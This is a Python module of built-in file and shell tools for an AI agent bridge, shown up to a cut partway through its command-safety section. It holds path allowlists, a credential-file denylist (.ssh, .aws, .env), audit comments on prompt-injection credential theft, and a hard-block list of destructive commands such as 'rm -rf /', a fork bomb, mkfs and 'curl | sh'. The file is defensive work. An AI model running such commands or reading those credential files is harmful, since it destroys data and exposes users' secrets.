"""Built-in tools: shell execution, file operations, directory listing."""
import collections
import fnmatch
import itertools
import json
import os
import posixpath
import re
import shlex
import shutil
import subprocess
import sys
import logging
import tempfile
import threading
import time
from pathlib import Path
from typing import Optional

from agent.agent_errors import CODE_BLOCKED, CODE_HANDLER, CODE_TIMEOUT, ToolError
from agent.agent_tools import register_tool

log = logging.getLogger("bridge.tools.builtin")


# ── Path Safety ───────────────────────────────────────────────
# Restrict file tools to safe directories to prevent agent (or hallucinated
# tool calls) from reading/writing sensitive system files.

_ALLOWED_AGENT_PREFIXES = ("/opt/app/", "/opt/models/", "/tmp/", "/home/")
_RECENT_AGENT_ARTIFACT_PATHS = collections.OrderedDict()
_RECENT_AGENT_ARTIFACT_LIMIT = 3000
_MANAGED_PYTHON_WARM: dict[str, float] = {}
_MANAGED_PYTHON_WARM_LOCK = threading.Lock()


def _posixish(path: str) -> str:
    return str(path).replace("\\", "/")


def _app_root_for_host() -> str:
    """Return the child-app root path as seen by this Python process.

    Production runs inside WSL where the app root is `/opt/app`. Some
    Playwright helpers start the bridge with Windows Python from this child
    directory; in that mode `/opt/app` is only a Linux alias, so map it to
    the real checkout root to keep live UI testing faithful to the app.
    """
    if os.name == "nt":
        return _posixish(Path(__file__).resolve().parent.parent)
    env_root = os.environ.get("TQ_APP_DIR", "").strip()
    if env_root:
        return _posixish(env_root)
    return "/opt/app"


def _coerce_agent_path(path: str) -> str:
    """Normalize user-facing app paths before allowlist validation.

    Agents naturally say `codex/site/index.html` or `/opt/app/codex/site`.
    Treat relative paths as child-app-relative, and translate `/opt/app` to
    the checkout root when the bridge is running under Windows Python.
    """
    raw = path.strip().replace("\\", "/")
    if not raw:
        return raw
    # Models frequently repeat a WSL path without its leading slash
    # (``mnt/e/...``). Treat that as the absolute mount it unambiguously
    # denotes instead of appending it to the current app root and creating
    # ``<app>/mnt/e/<app>/...`` duplicates. The same conversion keeps the
    # Windows-host bridge compatible with paths copied from WSL output.
    wsl_mount = re.match(r"^/?mnt/([A-Za-z])(?:/(.*))?$", raw)
    if wsl_mount:
        drive = wsl_mount.group(1).lower()
        suffix = (wsl_mount.group(2) or "").lstrip("/")
        if os.name == "nt":
            return f"{drive.upper()}:/" + suffix if suffix else f"{drive.upper()}:/"
        return posixpath.normpath(
            f"/mnt/{drive}" + ("/" + suffix if suffix else "")
        )
    if raw == "opt/app" or raw.startswith("opt/app/"):
        raw = "/" + raw
    elif raw == "opt/models" or raw.startswith("opt/models/"):
        raw = "/" + raw
    is_windows_abs = bool(re.match(r"^[A-Za-z]:/", raw)) or raw.startswith("//")
    if os.name == "nt":
        hybrid = re.match(r"^([A-Za-z]):/mnt/([A-Za-z])(?:/(.*))?$", raw)
        if hybrid and hybrid.group(1).lower() == hybrid.group(2).lower():
            suffix = (hybrid.group(3) or "").lstrip("/")
            return f"{hybrid.group(1)}:/" + suffix if suffix else f"{hybrid.group(1)}:/"
    if os.name != "nt" and re.match(r"^[A-Za-z]:/", raw):
        drive = raw[0].lower()
        suffix = raw[3:].lstrip("/")
        return posixpath.normpath(f"/mnt/{drive}" + ("/" + suffix if suffix else ""))
    if not raw.startswith("/") and not is_windows_abs:
        return posixpath.normpath(_app_root_for_host().rstrip("/") + "/" + raw)
    if raw == "/opt/app" or raw.startswith("/opt/app/"):
        suffix = raw[len("/opt/app"):].lstrip("/")
        root = _app_root_for_host().rstrip("/")
        # Windows helpers always need this alias translation.  POSIX/WSL
        # normally returns /opt/app unchanged, but an explicit TQ_APP_DIR (or
        # a test/live helper override) may expose the child checkout through a
        # different host path.  Honor that mapping there as well so existing
        # artifact contracts are read from the same root tools write to.
        if root and root != "/opt/app":
            return posixpath.normpath(
                root + ("/" + suffix if suffix else "")
            )
    return raw


def _is_windows_absolute_path(path: str) -> bool:
    return bool(re.match(r"^[A-Za-z]:/", path)) or path.startswith("//")


def _split_extra_write_prefixes(raw: str) -> list[str]:
    """Split extra write prefixes without breaking Windows drive letters."""
    out: list[str] = []
    cur: list[str] = []
    text = str(raw or "")
    for i, ch in enumerate(text):
        split = ch in ";\n\r"
        if ch == ":":
            prev_ch = text[i - 1] if i > 0 else ""
            next_ch = text[i + 1] if i + 1 < len(text) else ""
            split = not (prev_ch.isalpha() and next_ch in ("\\", "/"))
        if split:
            item = "".join(cur).strip()
            if item:
                out.append(item)
            cur = []
        else:
            cur.append(ch)
    item = "".join(cur).strip()
    if item:
        out.append(item)
    return out


# Audit F-04 hardening 2026-04-26: sensitive paths that are NEVER
# accepted, even when they sit inside an allowed prefix. The user
# preference (memory/feedback_model_browser_permissive.md) keeps
# /home + /mnt in the read allowlist for model-loading flexibility,
# but credentials inside /home/* would otherwise be reachable by a
# prompt-injection or compromised tool. The deny list catches the
# canonical credential dotfile / dotdir locations across SSH, GPG,
# AWS, GCP, Azure, kube, npm, pypi, and shell env files.
_SENSITIVE_PATH_FRAGMENTS = (
    "/.ssh/",
    "/.ssh",
    "/.gnupg/",
    "/.gnupg",
    "/.aws/",
    "/.aws",
    "/.azure/",
    "/.azure",
    "/.config/gcloud/",
    "/.config/gcloud",
    "/.kube/",
    "/.kube",
    "/.netrc",
    "/.npmrc",
    "/.pypirc",
    "/.docker/config.json",
    "/.docker/",
    "/.docker",
)
# Files and dotfiles whose suffix alone is sensitive regardless of
# directory. Checked against the path tail.
_SENSITIVE_FILENAME_SUFFIXES = (
    "/credentials",
    "/credentials.json",
    "/secrets",
    "/secrets.json",
    "/.env",
    "/.env.local",
    "/.env.production",
)


def _is_sensitive_path(normalized: str) -> bool:
    """Return True if the path matches the credential denylist."""
    # Prefix-anchored: match any allowed-prefix root + dotdir like
    # ``/home/user/.ssh`` or ``/home/user/.ssh/id_rsa``.
    for frag in _SENSITIVE_PATH_FRAGMENTS:
        if frag.endswith("/"):
            if frag in normalized:
                return True
        else:
            # Bare name match: path ends with /.ssh OR contains /.ssh/.
            if normalized.endswith(frag) or (frag + "/") in normalized:
                return True
    for suf in _SENSITIVE_FILENAME_SUFFIXES:
        if normalized.endswith(suf):
            return True
    return False


def _extra_allowed_prefixes():
    """Operator-configurable extension of the write-prefix allowlist.

    Reads ``TQ_AGENT_EXTRA_WRITE_PREFIXES`` (colon/semicolon-separated list) and
    returns the parsed tuple. Empty / unset → empty tuple. Reads on
    every call so operators can flip the env without restarting the
    bridge process for tests; the cost is one ``os.environ.get`` per
    file-tool call, negligible vs. the surrounding I/O.

    Closes the W6 #3 debt: pre-existing peer profiles like I17/I18/I19
    output draft text but the agent couldn't apply it because the
    source tree at ``/mnt/e/linux/template/...`` was excluded from
    the static allowlist. Operators set the env to that path and
    drafts become applyable.
    """
    raw = os.environ.get("TQ_AGENT_EXTRA_WRITE_PREFIXES", "")
    if not raw:
        return ()
    parts = [_coerce_agent_path(p) for p in _split_extra_write_prefixes(raw)]
    # Normalize trailing slash so the prefix-comparison loop sees them
    # in the same shape as the static tuple.
    return tuple(p if p.endswith("/") else p + "/" for p in parts)


def _all_allowed_agent_prefixes():
    allowed = list(_ALLOWED_AGENT_PREFIXES)
    # The UI and prompts use `/opt/app`, but in WSL installs it is commonly a
    # symlink into `/mnt/<drive>/...`. `_validate_agent_path` compares
    # realpaths, so include both the logical app root and its physical target.
    root = _app_root_for_host().rstrip("/")
    for candidate in (root, _posixish(os.path.realpath(root)) if root else ""):
        if candidate:
            prefix = candidate.rstrip("/") + "/"
            if prefix not in allowed:
                allowed.append(prefix)
    allowed.extend(_extra_allowed_prefixes())
    return tuple(allowed)


def _validate_agent_path(path):
    """Validate that a path is within allowed directories.
    Returns the normalized path, or None if blocked.

    Audit F-04 hardening 2026-04-26: credential paths
    (.ssh / .aws / .gnupg / .netrc / .env / etc.) are denied even
    when they sit inside an allowed prefix. Closes the prompt-
    injection credential-exfiltration vector while preserving the
    user-preferred /home + /mnt flexibility for model loading.

    Audit 2026-05-02: ``posixpath.realpath`` raises ``ValueError`` on
    paths containing embedded null bytes (e.g. ``?path=%00`` to the
    artifact endpoint). That ValueError previously propagated up to
    the bridge and emitted HTTP 500, suggesting a server bug. Treat
    any string ``realpath`` rejects as invalid and return None so the
    caller produces a clean 4xx.
    """
    if not path:
        return None
    if not isinstance(path, str):
        return None
    if "\x00" in path:
        # Defense-in-depth — most filesystems use NUL as a terminator,
        # so a NUL anywhere in the path is a strong injection signal.
        return None
    try:
        coerced = _coerce_agent_path(path)
        if os.name == "nt" and _is_windows_absolute_path(coerced):
            normalized = _posixish(os.path.realpath(coerced))
        else:
            normalized = _posixish(posixpath.realpath(coerced))
    except (ValueError, TypeError, OSError):
        return None
    # Block traversal (defense-in-depth after realpath)
    if ".." in normalized.split("/"):
        return None
    # F-04: credential denylist — applies even within allowed prefixes.
    if _is_sensitive_path(normalized):
        return None
    # Allow exact prefix matches and children. Static allowlist plus
    # any operator-configured extras via TQ_AGENT_EXTRA_WRITE_PREFIXES.
    allowed = _all_allowed_agent_prefixes()
    for prefix in allowed:
        prefix_norm = prefix.rstrip("/")
        if normalized == prefix_norm or normalized.startswith(prefix_norm + "/"):
            return normalized
    return None


def _validate_agent_read_path(path):
    """Validate a normal path or the active operation's read-only workspace."""
    workspace_root = _active_managed_workspace_root()
    if workspace_root and isinstance(path, str):
        raw = path.strip().replace("\\", "/")
        # Within a managed operation, an unqualified path names the managed
        # workspace, not TQ Server's own checkout.  Explicit /opt, /mnt and
        # drive-qualified paths retain their existing meaning.  This keeps a
        # supervisor asking for ``pyproject.toml`` from silently inspecting
        # TQ's pyproject when its assigned project lives elsewhere.
        explicit = bool(
            raw.startswith("/")
            or _is_windows_absolute_path(raw)
            or re.match(r"^(?:mnt/[A-Za-z]|opt/(?:app|models))(?:/|$)", raw)
        )
        if raw and not explicit and "\x00" not in raw:
            root = _canonical_scope_path(workspace_root).rstrip("/")
            target = _canonical_scope_path(root + "/" + raw)
            target_key = target.casefold() if os.name == "nt" else target
            root_key = root.casefold() if os.name == "nt" else root
            if (
                target
                and root
                and not _is_sensitive_path(target)
                and not _is_sensitive_path(root)
                and (target_key == root_key or target_key.startswith(root_key + "/"))
            ):
                return target
            return None
    validated = _validate_agent_path(path)
    if validated is not None:
        return validated
    if not workspace_root:
        return None
    target = _canonical_scope_path(path)
    root = _canonical_scope_path(workspace_root).rstrip("/")
    if (
        not target
        or not root
        or _is_sensitive_path(target)
        or _is_sensitive_path(root)
    ):
        return None
    if target == root or target.startswith(root + "/"):
        return target
    return None


def _active_managed_workspace_root() -> str:
    try:
        from agent.agent_context import get_managed_workspace_root
        return str(get_managed_workspace_root() or "").strip()
    except (ImportError, AttributeError, RuntimeError, TypeError, ValueError):
        return ""


def _managed_workspace_scope(path: str) -> tuple[str, str] | tuple[None, None]:
    """Return (operation root, relative prefix) for a scoped managed path."""
    workspace_root = _active_managed_workspace_root()
    if not workspace_root:
        return None, None
    target = _canonical_scope_path(path).rstrip("/")
    root = _canonical_scope_path(workspace_root).rstrip("/")
    target_key = target.casefold() if os.name == "nt" else target
    root_key = root.casefold() if os.name == "nt" else root
    if target_key == root_key:
        return root, ""
    prefix = root_key + "/"
    if target_key.startswith(prefix):
        return root, target[len(root) + 1:].replace("\\", "/")
    return None, None


def _is_explicit_agent_path(path: str) -> bool:
    raw = str(path or "").strip().replace("\\", "/")
    return bool(
        raw.startswith("/")
        or _is_windows_absolute_path(raw)
        or re.match(r"^(?:mnt/[A-Za-z]|opt/(?:app|models))(?:/|$)", raw)
    )


def _resolve_managed_workspace_path(path: str) -> str | None:
    """Resolve a path inside the active managed workspace.

    Unqualified worker paths are workspace-relative.  Explicit paths are
    accepted only when they remain inside that same workspace.  This mirrors
    managed reads without granting write authority by itself; the caller must
    still enforce the task's expected/allowed path contract.
    """
    workspace_root = _active_managed_workspace_root()
    raw = str(path or "").strip().replace("\\", "/")
    if not workspace_root or not raw or "\x00" in raw:
        return None
    root = _canonical_scope_path(workspace_root).rstrip("/")
    if not root or _is_sensitive_path(root):
        return None
    target = _canonical_scope_path(
        raw if _is_explicit_agent_path(raw) else root + "/" + raw
    )
    if not target or _is_sensitive_path(target):
        return None
    target_key = target.casefold() if os.name == "nt" else target
    root_key = root.casefold() if os.name == "nt" else root
    if target_key == root_key or target_key.startswith(root_key + "/"):
        return target
    return None


def _canonical_scope_path(path) -> str:
    try:
        coerced = _coerce_agent_path(str(path))
        if os.name == "nt" and _is_windows_absolute_path(coerced):
            return _posixish(os.path.realpath(coerced))
        return _posixish(posixpath.realpath(coerced))
    except (TypeError, ValueError, OSError):
        return _posixish(str(path))


def _remember_recent_agent_artifact_path(path: str) -> None:
    canonical = _canonical_scope_path(path)
    if not canonical or _is_sensitive_path(canonical):
        return
    _RECENT_AGENT_ARTIFACT_PATHS[canonical] = None
    _RECENT_AGENT_ARTIFACT_PATHS.move_to_end(canonical)
    while len(_RECENT_AGENT_ARTIFACT_PATHS) > _RECENT_AGENT_ARTIFACT_LIMIT:
        _RECENT_AGENT_ARTIFACT_PATHS.popitem(last=False)


def _validate_recent_agent_artifact_path(path: str) -> str | None:
    canonical = _canonical_scope_path(path)
    if (
        not canonical
        or _is_sensitive_path(canonical)
        or canonical not in _RECENT_AGENT_ARTIFACT_PATHS
    ):
        return None
    _RECENT_AGENT_ARTIFACT_PATHS.move_to_end(canonical)
    return canonical


def _current_task_write_scope_block(path) -> str:
    expected_paths, allowed_paths = _current_write_scope_paths()
    if not expected_paths and not allowed_paths:
        return ""
    target = _canonical_scope_path(path)
    expected = tuple(
        pattern for pattern in (
            _task_write_scope_pattern(value) for value in expected_paths
        ) if pattern
    )
    allowed = tuple(
        pattern for pattern in (
            _task_write_scope_pattern(value) for value in allowed_paths
        ) if pattern
    )
    if expected and not any(
        _task_write_scope_matches(target, pattern) for pattern in expected
    ):
        preview = ", ".join(sorted(expected)[:5])
        return (
            f"BLOCKED: Path '{path}' is outside this task's expected "
            f"artifact paths ({preview})"
        )
    if allowed and not any(
        _task_write_scope_matches(target, pattern) for pattern in allowed
    ):
        preview = ", ".join(sorted(allowed)[:5])
        return (
            f"BLOCKED: Path '{path}' is outside this request's allowed "
            f"artifact paths ({preview})"
        )
    if expected or allowed:
        return ""
    return ""

# ── Command Safety ─────────────────────────────────────────────

_STATIC_ARTIFACT_DIR_NAMES = {"pages", "scripts", "styles", "data", "assets"}


def _duplicate_static_dir_segment_block(path) -> str:
    norm = str(path or "").replace("\\", "/")
    parts = [part for part in norm.split("/") if part]
    for index in range(len(parts) - 1):
        current = parts[index].lower()
        if current in _STATIC_ARTIFACT_DIR_NAMES and current == parts[index + 1].lower():
            collapsed = parts[:index + 1] + parts[index + 2:]
            prefix = "/" if norm.startswith("/") else ""
            suggestion = prefix + "/".join(collapsed)
            return (
                "BLOCKED: duplicate static artifact directory segment "
                f"'{parts[index]}/{parts[index + 1]}' in path '{path}'. "
                f"Use '{suggestion}' instead."
            )
    return ""


def _collapse_duplicate_static_dir_segments(path) -> tuple[str, str]:
    """Collapse accidental duplicated static artifact directories.

    Local models commonly combine a worker root such as ``.../scripts`` with a
    relative filename such as ``scripts/nav.js`` and then keep retrying the
    blocked ``.../scripts/scripts/nav.js`` path. The write tools still validate
    the normalized path against the same allowlist and request scope; this only
    removes adjacent duplicate static directory names.
    """
    norm = str(path or "").replace("\\", "/")
    if not norm:
        return str(path or ""), ""
    parts = [part for part in norm.split("/") if part]
    if len(parts) < 2:
        return norm, ""
    collapsed: list[str] = []
    skipped: list[str] = []
    index = 0
    while index < len(parts):
        current = parts[index]
        collapsed.append(current)
        current_lower = current.lower()
        while (
            current_lower in _STATIC_ARTIFACT_DIR_NAMES
            and index + 1 < len(parts)
            and parts[index + 1].lower() == current_lower
        ):
            skipped.append(f"{parts[index]}/{parts[index + 1]}")
            index += 1
        index += 1
    if not skipped:
        return norm, ""
    prefix = "/" if norm.startswith("/") else ""
    normalized = prefix + "/".join(collapsed)
    note = (
        "normalized duplicate static artifact directory segment(s): "
        + ", ".join(skipped)
    )
    return normalized, note


_LOCAL_STATIC_WRITE_REF_RE = re.compile(
    r"""(?is)\b(src|href|poster)\s*=\s*["']([^"']+)["']"""
)
_LOCAL_STATIC_WRITE_SRCSET_RE = re.compile(
    r"""(?is)\bsrcset\s*=\s*["']([^"']+)["']"""
)
_LOCAL_STATIC_WRITE_CSS_URL_RE = re.compile(
    r"""(?is)\burl\(\s*["']?([^"')]+)["']?\s*\)"""
)
_LOCAL_STATIC_WRITE_EXT_RE = re.compile(
    r"(?i)\.(?:html|css|js|mjs|json|png|jpe?g|gif|svg|webp|avif|ico|"
    r"bmp|mp4|webm|mp3|wav|ogg|woff2?|ttf|otf|wasm)(?:[?#].*)?$"
)
_ROOT_INDEX_GENERIC_ASSET_STEMS = frozenset({
    "app", "main", "site", "theme", "router", "routing", "state",
    "filters", "interactions", "particles",
})


def _has_static_id(content: str, element_id: str) -> bool:
    return bool(re.search(
        r"""(?is)\bid\s*=\s*["']""" + re.escape(element_id) + r"""["']""",
        str(content or ""),
    ))


def _has_data_favicon(content: str) -> bool:
    return bool(re.search(
        r"""(?is)<link\b(?=[^>]*\brel\s*=\s*["'][^"']*\bicon\b[^"']*["'])"""
        r"""(?=[^>]*\bhref\s*=\s*["']data:,["'])""",
        str(content or ""),
    ))


def _requires_data_favicon(refs) -> bool:
    for ref in refs or ():
        normalized = str(ref or "").strip().lower()
        if normalized in {"data:,", "data:"}:
            return True
    return False


def _root_index_static_write_block(path: str, content: str) -> str:
    if os.path.basename(str(path or "")).lower() != "index.html":
        return ""
    directory = os.path.dirname(str(path or ""))
    if not directory:
        return ""

    if os.path.isfile(path):
        try:
            previous = open(path, "r", encoding="utf-8", errors="replace").read(262144)
        except OSError:
            previous = ""
        removed = [
            element_id
            for element_id in ("demo-title", "particle-canvas", "counter")
            if _has_static_id(previous, element_id)
            and not _has_static_id(content, element_id)
        ]
        if removed:
            return (
                "BLOCKED: write rejected - root index removed required "
                "interactive element(s): "
                + ", ".join(f"#{item}" for item in removed)
            )
        if _has_data_favicon(previous) and not _has_data_favicon(content):
            return (
                "BLOCKED: write rejected - root index removed required "
                "data favicon link"
            )

    try:
        from agent.agent_context import get_required_artifact_refs
        allowed_refs = {
            str(ref or "").replace("\\", "/").lower().strip("/")
            for ref in get_required_artifact_refs()
            if str(ref or "").strip()
        }
    except Exception:
        allowed_refs = set()

    bad_assets = []
    seen = set()
    for attr, ref in _local_static_ref_entries_for_write(path, content):
        if attr not in {"src", "href"}:
            continue
        clean = str(ref or "").split("#", 1)[0].split("?", 1)[0].strip()
        if not clean:
            continue
        clean = clean.replace("\\", "/").lstrip("./")
        match = re.match(r"(?i)^(scripts|styles)/([^/]+)\.(js|mjs|css)$", clean)
        if not match:
            continue
        stem = match.group(2).lower()
        if stem in _ROOT_INDEX_GENERIC_ASSET_STEMS:
            continue
        key = clean.lower()
        if key in allowed_refs:
            continue
        page_path = os.path.join(directory, "pages", stem + ".html")
        if not os.path.isfile(page_path):
            continue
        if key in seen:
            continue
        seen.add(key)
        bad_assets.append(clean)
    if bad_assets:
        preview = ", ".join(bad_assets[:8])
        if len(bad_assets) > 8:
            preview += f", ... (+{len(bad_assets) - 8} more)"
        return (
            "BLOCKED: write rejected - root index page-specific asset(s) "
            f"must stay on child pages: {preview}"
        )
    return ""


def _current_write_scope_paths() -> tuple[tuple[str, ...], tuple[str, ...]]:
    try:
        from agent.agent_context import (
            get_allowed_write_paths,
            get_expected_write_paths,
        )
        expected_paths = get_expected_write_paths()
        allowed_paths = get_allowed_write_paths()
    except Exception:
        expected_paths = ()
        allowed_paths = ()
    return tuple(expected_paths or ()), tuple(allowed_paths or ())


def _task_write_scope_pattern(path: str) -> str:
    raw = str(path or "").strip().replace("\\", "/")
    if not raw or "\x00" in raw:
        return ""
    workspace_root = _active_managed_workspace_root()
    if workspace_root and not _is_explicit_agent_path(raw):
        raw = _canonical_scope_path(workspace_root).rstrip("/") + "/" + raw
    return _canonical_scope_path(raw)


def _task_write_scope_matches(target: str, pattern: str) -> bool:
    target_key = str(target or "").replace("\\", "/")
    pattern_key = str(pattern or "").replace("\\", "/")
    if os.name == "nt":
        target_key = target_key.casefold()
        pattern_key = pattern_key.casefold()
    if not any(char in pattern_key for char in "*?["):
        return target_key == pattern_key
    # ``dir/**`` owns the directory tree.  fnmatch supplies the remaining
    # bounded glob behavior for orchestrator-authored file patterns.
    if pattern_key.endswith("/**") and target_key == pattern_key[:-3].rstrip("/"):
        return True
    return fnmatch.fnmatchcase(target_key, pattern_key)


def _validate_task_scoped_agent_path(path: str) -> str | None:
    expected_paths, allowed_paths = _current_write_scope_paths()
    if not expected_paths and not allowed_paths:
        return None
    raw = str(path or "").replace("\\", "/").strip()
    target = _resolve_managed_workspace_path(path) or _canonical_scope_path(path)
    if not target or _is_sensitive_path(target):
        return None
    expected = {
        _task_write_scope_pattern(expected)
        for expected in expected_paths
        if str(expected or "").strip()
    }
    allowed = {
        _task_write_scope_pattern(allowed)
        for allowed in allowed_paths
        if str(allowed or "").strip()
    }
    if expected and any(_task_write_scope_matches(target, item) for item in expected):
        return target
    if allowed and any(_task_write_scope_matches(target, item) for item in allowed):
        return target
    repair_scope = expected or allowed
    if "..." in raw and repair_scope:
        suffix = raw.rsplit("...", 1)[-1].strip("/")
        if suffix:
            suffix = posixpath.normpath(suffix)
            matches = [
                candidate
                for candidate in repair_scope
                if (
                    candidate.endswith("/" + suffix)
                    or candidate == suffix
                )
            ]
            if len(matches) == 1:
                return matches[0]
        basename = posixpath.basename(raw)
        if basename and basename not in {"...", ".", "/"}:
            matches = [
                candidate for candidate in repair_scope
                if posixpath.basename(candidate) == basename
            ]
            if len(matches) == 1:
                return matches[0]
    return None


def _validate_agent_write_path(path: str) -> str | None:
    """Validate a write path, binding managed relative paths to their project."""
    workspace_root = _active_managed_workspace_root()
    expected_paths, allowed_paths = _current_write_scope_paths()
    if expected_paths or allowed_paths:
        scoped = _validate_task_scoped_agent_path(path)
        if scoped is not None:
            return scoped
        # Never reinterpret a managed worker's relative project path as a TQ
        # Server source path when its ownership contract does not match.
        if workspace_root and not _is_explicit_agent_path(path):
            return None
    return _validate_agent_path(path)


def _local_static_ref_entries_for_write(path: str, content: str) -> list[tuple[str, str]]:
    lower = str(path or "").lower()
    if not lower.endswith((".html", ".htm", ".css")):
        return []
    refs = [
        (match.group(1).lower(), match.group(2).strip())
        for match in _LOCAL_STATIC_WRITE_REF_RE.finditer(str(content or ""))
    ]
    for match in _LOCAL_STATIC_WRITE_SRCSET_RE.finditer(str(content or "")):
        refs.extend(
            ("srcset", part.strip().split()[0])
            for part in match.group(1).split(",")
            if part.strip()
        )
    refs.extend(
        ("url", match.group(1).strip())
        for match in _LOCAL_STATIC_WRITE_CSS_URL_RE.finditer(str(content or ""))
    )
    return refs


def _local_static_refs_for_write(path: str, content: str) -> list[str]:
    return [ref for _kind, ref in _local_static_ref_entries_for_write(path, content)]


def _static_write_content_type_block(path: str, content: str) -> str:
    basename = os.path.basename(str(path or ""))
    ext = os.path.splitext(basename)[1].lower()
    text = str(content or "").lstrip()
    if ext in {".html", ".htm"}:
        if not re.search(
            r"(?is)<!doctype\s+html|<html\b|<head\b|<body\b|<main\b|"
            r"<section\b|<nav\b|<div\b|<script\b|<link\b",
            text,
        ):
            return (
                "BLOCKED: write rejected - HTML artifact content does not "
                f"look like HTML: {path}"
            )
        if re.search(r"(?is)<htmll\b", text):
            return (
                "BLOCKED: write rejected - HTML artifact contains a malformed "
                f"<htmll> tag; use <html>: {path}"
            )
        if re.search(r"(?is)<script\b[^>]*\btype\s*=\s*['\"]module['\"]", text):
            return (
                "BLOCKED: write rejected - HTML artifact uses a module script, "
                f"which is not direct-disk safe for this static artifact: {path}"
            )
        if re.search(
            r"(?is)<(?:h1|h2|h3|nav|main|section|article|ul|ol|a)\b"
            r"[^>]*\bid\s*=\s*['\"]status['\"]",
            text,
        ):
            return (
                "BLOCKED: write rejected - HTML artifact puts id=\"status\" "
                "on layout or heading content; use a small child status "
                f"element so scripts do not rewrite the page title: {path}"
            )
        if re.search(r"(?is)<body\b[^>]*\bid\s*=\s*['\"]status['\"]", text):
            return (
                "BLOCKED: write rejected - HTML artifact puts id=\"status\" "
                "on <body>; use a child status element so scripts do not wipe "
                f"the whole page: {path}"
            )
        status_node = re.search(
            r"(?is)<(?P<tag>[a-z][\w:-]*)\b[^>]*\bid\s*=\s*['\"]status['\"][^>]*>"
            r"(?P<body>.*?)</(?P=tag)>",
            text,
        )
        if status_node and re.search(
            r"(?is)<(?:h1|nav|main|section|article|ul|ol|a)\b",
            status_node.group("body"),
        ):
            return (
                "BLOCKED: write rejected - HTML artifact wraps layout content "
                "inside id=\"status\"; use a small child status element so "
                f"scripts do not wipe the page: {path}"
            )
        root_index_block = _root_index_static_write_block(path, content)
        if root_index_block:
            return root_index_block
    elif ext == ".css":
        if re.search(r"(?is)<!doctype\s+html|<html\b|<body\b", text):
            return (
                "BLOCKED: write rejected - CSS artifact content looks like "
                f"HTML: {path}"
            )
    elif ext in {".js", ".mjs"}:
        if re.search(r"(?is)^\s*(?:<!doctype\s+html|<html\b|<body\b)", text):
            return (
                "BLOCKED: write rejected - JavaScript artifact content looks "
                f"like HTML: {path}"
            )
    elif ext == ".json":
        try:
            import json as _json
            _json.loads(str(content or ""))
        except Exception as exc:
            return (
                "BLOCKED: write rejected - JSON artifact content is invalid: "
                f"{path}: {exc}"
            )
    return ""


def _static_write_required_refs_block(path: str, content: str) -> str:
    try:
        from agent.agent_context import get_required_artifact_refs
        required = [
            str(ref or "").strip()
            for ref in get_required_artifact_refs()
            if str(ref or "").strip()
        ]
    except Exception:
        required = []
    if not required:
        return ""
    content_text = str(content or "")
    missing = _static_write_missing_required_refs(path, content_text, required)
    if not missing:
        return ""
    preview = ", ".join(missing[:8])
    if len(missing) > 8:
        preview += f", ... (+{len(missing) - 8} more)"
    return (
        "BLOCKED: write rejected - expected artifact missing required "
        f"reference(s): {path}; {preview}"
    )


def _static_write_missing_required_refs(path: str, content: str, required) -> list[str]:
    content_text = str(content or "")
    is_html = str(path or "").lower().endswith((".html", ".htm"))
    missing = []
    try:
        from agent.agent_tasks import (
            _artifact_has_required_ref,
            _display_required_ref,
        )
    except Exception:
        _artifact_has_required_ref = None
        _display_required_ref = None
    for ref in required:
        ref_text = str(ref or "").strip()
        if not ref_text:
            continue
        if _requires_data_favicon([ref_text]) and is_html:
            if not _has_data_favicon(content_text):
                missing.append(ref_text)
            continue
        try:
            if _artifact_has_required_ref and _artifact_has_required_ref(
                path, content_text, ref_text
            ):
                continue
        except Exception:
            pass
        if ref_text not in content_text:
            try:
                missing.append(_display_required_ref(ref_text) if _display_required_ref else ref_text)
            except Exception:
                missing.append(ref_text)
    return missing


def _static_write_allowed_scope_block(
    path: str,
    content: str,
    *,
    require_existing_refs: bool = False,
) -> str:
    """Reject scoped web writes that invent local files outside the contract."""
    # Required artifact references are an active write contract even when the
    # caller did not also provide an explicit multi-file allowlist. Validate
    # them before the scope-only fast exits so a write cannot bypass the
    # contract merely by omitting expected/allowed path metadata.
    required_refs_block = _static_write_required_refs_block(path, content)
    if required_refs_block:
        return required_refs_block
    expected_paths, allowed_paths = _current_write_scope_paths()
    scoped_paths = tuple(expected_paths or ()) + tuple(allowed_paths or ())
    if not scoped_paths and not require_existing_refs:
        return ""
    allowed = {
        _canonical_scope_path(path)
        for path in scoped_paths
        if str(path or "").strip()
    }
    if not allowed and not require_existing_refs:
        return ""
    directory = os.path.dirname(str(path or ""))
    if not directory:
        return ""
    content_type_block = _static_write_content_type_block(path, content)
    if content_type_block:
        return content_type_block
    bad_refs = []
    seen = set()
    for attr, ref in _local_static_ref_entries_for_write(path, content):
        if not ref or ref.startswith(("#", "//", "/")):
            continue
        if re.match(r"(?i)^[a-z][a-z0-9+.-]*:", ref):
            continue
        clean = ref.split("#", 1)[0].split("?", 1)[0].strip()
        if not clean:
            continue
        clean = clean.replace("\\", "/")
        candidate = os.path.normpath(os.path.join(directory, *clean.split("/")))
        has_file_ext = bool(_LOCAL_STATIC_WRITE_EXT_RE.search(clean))
        if not has_file_ext:
            if attr != "href" or os.path.exists(candidate):
                continue
        elif os.path.isfile(candidate):
            continue
        if allowed and _canonical_scope_path(candidate) in allowed:
            continue
        key = clean.lower()
        if key in seen:
            continue
        seen.add(key)
        bad_refs.append(clean)
    if not bad_refs:
        return ""
    preview = ", ".join(bad_refs[:8])
    if len(bad_refs) > 8:
        preview += f", ... (+{len(bad_refs) - 8} more)"
    return (
        "BLOCKED: write rejected - local reference(s) outside this request's "
        f"allowed artifact paths: {preview}"
    )


# Phase 5.6: second-line defense. The tokenizer below is the primary
# classifier; these patterns catch anything the argv analysis misses
# (e.g. an obfuscated fork bomb). Name kept historically greppable.
_HARD_BLOCK_PATTERNS = [
    "rm -rf /", "rm -rf /*", "mkfs", "dd if=", "> /dev/sd", ":(){ :|:& };:",
    "chmod -R 777 /", "shutdown", "reboot", "init 0", "init 6",
    "wipefs", "shred ", "fdisk ", "parted ", "format c:",
    "del /s /q", "> /dev/null 2>&1 &", ":()",
    # Encoding bypass attempts
    "\\x72\\x6d", "$'\\x72\\x6d'",
]

# Compound operators chain commands — a full bash parser is out of scope,
# so any use in unquoted context escalates to 'destructive'. Catches
# ``curl | sh``, ``foo && rm -rf /``, ``$(wget evil.sh)``, backticks.
_COMPOUND_OPERATORS = ("&&", "||", ";", "|", "$(", "<(", ">(", "`")
_SEQUENCE_OPERATORS = ("&&", "||")

# argv[0] basenames that are destructive regardless of arguments.
_DESTRUCTIVE_TOOLS = frozenset({
    "mkfs", "dd", "shutdown", "reboot", "halt", "poweroff", "wipefs",
    "shred", "fdisk", "parted",
})

# argv[0] basenames that are "write" class — allowed under normal sandbox
# modes, gated by HITL when the agent profile asks.
